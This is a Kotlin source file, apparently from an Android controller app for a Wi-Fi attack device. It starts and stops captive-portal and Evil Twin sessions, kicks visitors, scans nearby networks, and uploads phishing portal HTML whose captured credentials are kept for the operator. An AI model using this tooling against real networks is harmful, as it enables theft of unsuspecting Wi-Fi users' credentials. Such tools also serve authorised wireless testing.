internal fun MainViewModel.stopRemotePortalImpl(feature: RemotePortalFeature) {
    if (_remotePortalBusy.value) return
    val connection = remotePortalConnection() ?: run {
        _toastMessage.value = "Remote API is not paired."
        return
    }
    _remotePortalBusy.value = true
    scope.launch {
        try {
            val response = remotePortalHttpRequest(
                connection,
                "POST",
                "/api/v1/portal/stop",
            )
            if (response?.code in 200..299) {
                remotePortalSessionActive = false
                _remotePortalStatus.update {
                    it.copy(
                        reachable = true,
                        running = false,
                        transitionPending = true,
                        visitors = emptyList(),
                        message = "Portal stopping. Reconnect to the management AP, then tap Refresh.",
                        updatedAtMs = System.currentTimeMillis(),
                    )
                }
                appendLog("Remote ${feature.label} stop requested.", tag = "network")
                appendRemotePortalLogImpl("${feature.label}: stop requested.")
                _toastMessage.value = "Remote ${feature.label} stopping; reconnect to the management AP."
                scope.launch {
                    // Allow the final status, submission, and capture-drain poll
                    // to run before closing the credential session.
                    delay(5_000)
                    if (feature == RemotePortalFeature.EVIL_TWIN) {
                        finishRemoteEvilTwinSessionImpl()
                    } else {
                        finishActiveCredentialSession()
                    }
                    finishRemoteEvilTwinCaptureImpl()
                    if (_remotePortalActiveFeature.value == feature) {
                        _remotePortalActiveFeature.value = null
                    }
                    // Remote portal/Evil Twin events belong to the active
                    // feature only. Never leave one feature's live log visible
                    // when the other feature is opened or after a stop.
                    _remotePortalEvents.value = emptyList()
                    _remotePortalSubmissions.value = emptyList()
                    remotePortalLastProcessedSubmissionId = 0L
                    remotePortalLastProcessedEventId = 0L
                    remotePortalSessionKey = ""
                    clearRemotePortalCursor()
                    // Preserve captured credentials/results after a stop so the
                    // operator can still review them. The next start clears
                    // these lists before the new session begins.
                    _portalVisitors.value = emptyList()
                    _evilTwinVisitors.value = emptyList()
                }
            } else if (response != null) {
                val error = remotePortalError(response.body, "Remote stop failed (HTTP ${response.code}).")
                _toastMessage.value = error
            } else {
                _toastMessage.value = "Could not reach the Remote API to stop ${feature.label}."
            }
        } finally {
            _remotePortalBusy.value = false
        }
    }
}

internal fun MainViewModel.kickRemotePortalVisitorImpl(mac: String) {
    if (mac.isBlank()) return
    val connection = remotePortalConnection() ?: run {
        _toastMessage.value = "Remote API is not paired."
        return
    }
    scope.launch {
        val response = remotePortalHttpRequest(
            connection,
            "POST",
            "/api/v1/portal/visitors/kick",
            "mac=${queryEncode(mac)}",
        )
        if (response?.code in 200..299) {
            _toastMessage.value = "Visitor disconnect requested."
            appendRemotePortalLogImpl("Visitor kick requested: $mac")
            refreshRemotePortalStatusImpl(RemotePortalFeature.CAPTIVE_PORTAL)
        } else if (response != null) {
            _toastMessage.value = remotePortalError(
                response.body,
                "Visitor kick failed (HTTP ${response.code}).",
            )
        } else {
            _toastMessage.value = "Visitor kick request timed out."
        }
    }
}

internal fun MainViewModel.remotePortalPollDelayMs(): Long = REMOTE_PORTAL_POLL_INTERVAL_MS


private fun parseRemoteScanNetworks(body: String): Pair<Int, List<RemoteWifiNetwork>>? {
    val json = runCatching { JSONObject(body) }.getOrNull() ?: return null
    if (!json.optBoolean("ok", false)) return null
    val scanId = json.optInt("scan_id", 0)
    val networks = mutableListOf<RemoteWifiNetwork>()
    json.optJSONArray("results")?.let { array ->
        for (index in 0 until array.length()) {
            val item = array.optJSONObject(index) ?: continue
            networks += RemoteWifiNetwork(
                ssid = item.optString("ssid", ""),
                bssid = item.optString("bssid", ""),
                channel = item.optInt("channel", 0),
                rssi = item.optInt("rssi", -127),
                security = item.optString("security", ""),
                vendor = item.optString("vendor", ""),
                wps = item.optBoolean("wps", false),
            )
        }
    }
    return scanId to networks
}

private suspend fun MainViewModel.loadRemoteScanResults(
    connection: RemotePortalConnection,
): RemoteWifiScanState? {
    val statusResponse = remotePortalHttpRequest(
        connection,
        "GET",
        "/api/v1/wifi/scan/status",
    ) ?: return null
    val status = runCatching { JSONObject(statusResponse.body) }.getOrNull() ?: return null
    if (statusResponse.code !in 200..299 || !status.optBoolean("ok", false)) return null
    if (status.optBoolean("scanning", false)) {
        return RemoteWifiScanState(
            scanning = true,
            scanId = status.optInt("scan_id", 0),
            total = status.optInt("count", 0),
            updatedAtMs = System.currentTimeMillis(),
        )
    }
    val scanId = status.optInt("scan_id", 0)
    val total = status.optInt("count", 0)
    val scanError = status.optString("error", "")
    if (scanId <= 0 || scanError.isNotBlank()) {
        return RemoteWifiScanState(
            scanning = false,
            scanId = scanId,
            total = total,
            error = scanError.ifBlank { "No remote scan results." },
            updatedAtMs = System.currentTimeMillis(),
        )
    }
    if (total <= 0) {
        // A completed scan can legitimately have zero APs. This is an empty
        // state in the shared picker, not an error card.
        return RemoteWifiScanState(
            scanning = false,
            scanId = scanId,
            total = 0,
            networks = emptyList(),
            error = "",
            updatedAtMs = System.currentTimeMillis(),
        )
    }

    val networks = mutableListOf<RemoteWifiNetwork>()
    var offset = 0
    while (offset < total) {
        val response = remotePortalHttpRequest(
            connection,
            "GET",
            "/api/v1/wifi/scan/results",
            "offset=$offset&limit=8",
        ) ?: return null
        val parsed = parseRemoteScanNetworks(response.body) ?: return null
        networks += parsed.second
        val next = runCatching {
            JSONObject(response.body).optInt("next_offset", networks.size)
        }.getOrDefault(networks.size)
        if (next <= offset) break
        offset = next
    }
    return RemoteWifiScanState(
        scanning = false,
        scanId = scanId,
        total = total,
        networks = networks,
        updatedAtMs = System.currentTimeMillis(),
    )
}

internal fun MainViewModel.startRemoteWifiScanImpl() {
    if (_remoteWifiScanBusy.value || remoteWifiScanJob?.isActive == true) return
    if (_remoteCaptureOperation.value.isInProgress ||
        _remoteHandshakeCaptureBusy.value ||
        _remoteHandshakeDownloading.value
    ) {
        _toastMessage.value = "Finish or cancel the active remote capture before scanning."
        return
    }
    if (_remotePortalActiveFeature.value != null || _remotePortalBusy.value) {
        _toastMessage.value = "Stop the active Remote Portal or Evil Twin session before scanning."
        return
    }
    val connection = remotePortalConnection() ?: run {
        _toastMessage.value = "Remote API is not paired."
        return
    }
    val nowMs = System.currentTimeMillis()
    val generation = ++remoteWifiScanGeneration
    remoteWifiScanJob?.cancel()
    _remoteWifiScanBusy.value = true
    // Clear the previous scan list before starting so stale APs can never be
    // selected as if they belonged to the new scan.
    _remoteWifiScan.value = RemoteWifiScanState(
        scanning = true,
        updatedAtMs = nowMs,
    )
    remoteWifiScanJob = scope.launch {
        val policy = remoteScanPolicy
        val startedAtMs = System.currentTimeMillis()
        try {
            val response = remotePortalHttpRequest(
                connection,
                "POST",
                "/api/v1/wifi/scan",
                "band=auto&settle_ms=900&dwell_ms=300",
                timeoutMs = 10_000,
            )
            if (response?.code !in 200..299) {
                _remoteWifiScan.update {
                    it.copy(
                        scanning = false,
                        error = response?.let {
                            remotePortalError(it.body, "Remote scan failed.")
                        } ?: "Remote scan request timed out.",
                        updatedAtMs = System.currentTimeMillis(),
                    )
                }
                return@launch
            }
            var consecutiveMisses = 0
            while (currentCoroutineContext().isActive) {
                if (policy.isTimedOut(startedAtMs, System.currentTimeMillis())) {
                    _remoteWifiScan.update {
                        it.copy(
                            scanning = false,
                            error = "Remote scan timed out.",
                            updatedAtMs = System.currentTimeMillis(),
                        )
                    }
                    return@launch
                }
                delay(policy.pollIntervalMs)
                val loaded = loadRemoteScanResults(connection)
                if (loaded == null) {
                    consecutiveMisses += 1
                    if (policy.shouldAbortAfterMisses(consecutiveMisses)) {
                        _remoteWifiScan.update {
                            it.copy(
                                scanning = false,
                                error = "Lost Remote API connection during scan after " +
                                    "${policy.maxConsecutiveMisses} retries.",
                                updatedAtMs = System.currentTimeMillis(),
                            )
                        }
                        return@launch
                    }
                    continue
                }
                consecutiveMisses = 0
                _remoteWifiScan.value = loaded
                if (!loaded.scanning) return@launch
            }
        } catch (cancelled: CancellationException) {
            if (generation == remoteWifiScanGeneration) {
                _remoteWifiScan.update {
                    it.copy(scanning = false, updatedAtMs = System.currentTimeMillis())
                }
            }
            throw cancelled
        } finally {
            if (generation == remoteWifiScanGeneration) {
                remoteWifiScanJob = null
                _remoteWifiScanBusy.value = false
            }
        }
    }
}

internal fun MainViewModel.cancelRemoteWifiScanImpl() {
    remoteWifiScanGeneration++
    remoteWifiScanJob?.cancel()
    remoteWifiScanJob = null
    _remoteWifiScanBusy.value = false
    _remoteWifiScan.update {
        it.copy(
            scanning = false,
            error = "",
            updatedAtMs = System.currentTimeMillis(),
        )
    }
}

internal fun MainViewModel.refreshRemoteWifiScanImpl() {
    if (_remoteWifiScanBusy.value || remoteWifiScanJob?.isActive == true) return
    if (_remoteCaptureOperation.value.isInProgress) return
    val connection = remotePortalConnection() ?: run {
        _toastMessage.value = "Remote API is not paired."
        return
    }
    val generation = ++remoteWifiScanGeneration
    _remoteWifiScanBusy.value = true
    remoteWifiScanJob = scope.launch {
        try {
            var loaded: RemoteWifiScanState? = null
            for (attempt in 0 until 4) {
                loaded = loadRemoteScanResults(connection)
                if (loaded != null) break
                if (attempt < 3) delay(750L * (attempt + 1))
            }
            if (loaded == null) {
                _remoteWifiScan.update {
                    it.copy(
                        scanning = false,
                        error = "Could not load remote scan results after 4 attempts.",
                        updatedAtMs = System.currentTimeMillis(),
                    )
                }
            } else {
                _remoteWifiScan.value = loaded
            }
        } catch (cancelled: CancellationException) {
            throw cancelled
        } finally {
            if (generation == remoteWifiScanGeneration) {
                remoteWifiScanJob = null
                _remoteWifiScanBusy.value = false
            }
        }
    }
}

internal fun MainViewModel.setRemoteHtmlFileImpl(uri: android.net.Uri, name: String?) {
    val displayName = name?.let { safeSafBasename(it, "HTML template.html") }
        ?: resolveSafDisplayName(uri, "HTML template.html")
    val size = querySafSize(uri)
    if (size != null && size > com.swp81x.nrsuite.core.portal.HtmlTemplateStore.MAX_TEMPLATE_BYTES) {
        _remoteHtmlTemplateMessage.value =
            "HTML file is ${size} bytes; firmware limit is " +
                "${com.swp81x.nrsuite.core.portal.HtmlTemplateStore.MAX_TEMPLATE_BYTES} bytes."
        _remoteHtmlTemplateMessageError.value = true
        return
    }
    _remoteHtmlSelectedUri.value = uri
    _remoteHtmlSelectedSize.value = size
    _remoteHtmlTemplateId.value = null
    _remoteHtmlTemplateName.value = displayName
    _remoteHtmlTemplateMessage.value =
        "Selected '$displayName'. It will be uploaded when Start is pressed."
    _remoteHtmlTemplateMessageError.value = false
    appendRemotePortalLogImpl("HTML file selected: $displayName")
}

internal fun MainViewModel.selectRemoteHtmlTemplateImpl(id: String) {
    val template = _htmlTemplates.value.firstOrNull { it.id == id } ?: return
    _remoteHtmlSelectedUri.value = null
    _remoteHtmlSelectedSize.value = template.sizeBytes
    _remoteHtmlTemplateId.value = template.id
    _remoteHtmlTemplateName.value = template.name
    _remoteHtmlTemplateMessage.value =
        "Selected '${template.name}'. It will be uploaded when Start is pressed."
    _remoteHtmlTemplateMessageError.value = false
}

private suspend fun MainViewModel.uploadRemoteHtmlTemplateSuspend(
    connection: RemotePortalConnection,
    ssid: String,
): Boolean {
    val selectedTemplate = _htmlTemplates.value.firstOrNull {
        it.id == _remoteHtmlTemplateId.value
    }
    val selectedUri = _remoteHtmlSelectedUri.value
        ?: selectedTemplate?.let { runCatching { htmlTemplateStore.uri(it) }.getOrNull() }
    val selectedName = _remoteHtmlTemplateName.value ?: selectedTemplate?.name ?: "HTML file"
    if (selectedUri == null) {
        _remoteHtmlTemplateMessage.value = "Select an HTML template or file first."
        _remoteHtmlTemplateMessageError.value = true
        return false
    }
    var renderedFile: File? = null
    _remoteHtmlTemplateUploading.value = true
    _remoteHtmlTemplateProgress.value = 0
    _remoteHtmlTemplateMessage.value = "Rendering and uploading $selectedName…"
    _remoteHtmlTemplateMessageError.value = false
    try {
        renderedFile = withContext(Dispatchers.IO) {
            runCatching {
                val uri = selectedUri
                val directory = File(app.cacheDir, "remote_portal").apply { mkdirs() }
                val file = File(directory, "remote_${System.currentTimeMillis()}.html")
                app.contentResolver.openInputStream(uri)?.use { source ->
                    file.outputStream().use { output ->
                        PortalHtmlRenderer.render(source, output, ssid.ifBlank { "Free WiFi" })
                    }
                } ?: error("Could not open selected HTML template")
                check(file.length() in 1..(24 * 1024L)) {
                    "Rendered HTML must be between 1 and 24576 bytes"
                }
                file
            }.getOrNull()
        }
        if (renderedFile == null) {
            _remoteHtmlTemplateMessage.value = "Could not render the selected HTML template."
            _remoteHtmlTemplateMessageError.value = true
            return false
        }

        val total = renderedFile.length().toInt()
        val reset = remotePortalHttpRequestWithRetry(
            connection,
            "POST",
            "/api/v1/portal/template/reset",
            "size=$total",
        )
        if (reset?.code !in 200..299) {
            _remoteHtmlTemplateMessage.value = reset?.let {
                remotePortalError(it.body, "Remote template reset failed.")
            } ?: "Remote template reset timed out."
            _remoteHtmlTemplateMessageError.value = true
            return false
        }

        val buffer = ByteArray(512)
        var offset = 0
        renderedFile.inputStream().buffered().use { input ->
            while (offset < total) {
                val read = input.read(buffer, 0, minOf(buffer.size, total - offset))
                if (read <= 0) error("HTML ended before expected size")
                val last = offset + read >= total
                val encoded = android.util.Base64.encodeToString(
                    buffer,
                    0,
                    read,
                    android.util.Base64.NO_WRAP,
                )
                val chunk = remotePortalHttpRequestWithRetry(
                    connection,
                    "POST",
                    "/api/v1/portal/template/chunk",
                    "offset=$offset&last=$last&data=${queryEncode(encoded)}",
                    timeoutMs = 8_000,
                )
                if (chunk?.code !in 200..299) {
                    _remoteHtmlTemplateMessage.value = chunk?.let {
                        remotePortalError(it.body, "Remote template chunk rejected.")
                    } ?: "Remote template chunk timed out at offset $offset."
                    _remoteHtmlTemplateMessageError.value = true
                    return false
                }
                offset += read
                _remoteHtmlTemplateProgress.value =
                    ((offset.toLong() * 100L) / total.toLong()).toInt().coerceIn(0, 100)
            }
        }

        val statusResponse = remotePortalHttpRequestWithRetry(
            connection,
            "GET",
            "/api/v1/portal/template/status",
        )
        val statusJson = statusResponse?.body?.let {
            runCatching { JSONObject(it) }.getOrNull()
        }
        if (statusResponse?.code !in 200..299 ||
            statusJson?.optBoolean("html_complete", false) != true
        ) {
            _remoteHtmlTemplateMessage.value = "Device did not confirm template completion."
            _remoteHtmlTemplateMessageError.value = true
            return false
        }
        _remoteHtmlTemplateProgress.value = 100
        _remoteHtmlTemplateMessage.value =
            "Uploaded '$selectedName' (${statusJson.optInt("html_size", total)} bytes)."
        _remoteHtmlTemplateMessageError.value = false
        appendRemotePortalLogImpl("HTML uploaded: $selectedName ($total bytes).")
        return true
    } finally {
        renderedFile?.delete()
        _remoteHtmlTemplateUploading.value = false
    }
}


internal fun MainViewModel.clearRemoteWifiScanImpl() {
    // Leaving/re-entering a capture screen clears stale scan results and
    // cancels any scan still owned by the previous screen.
    cancelRemoteWifiScanImpl()
    _remoteWifiScan.value = RemoteWifiScanState()
}
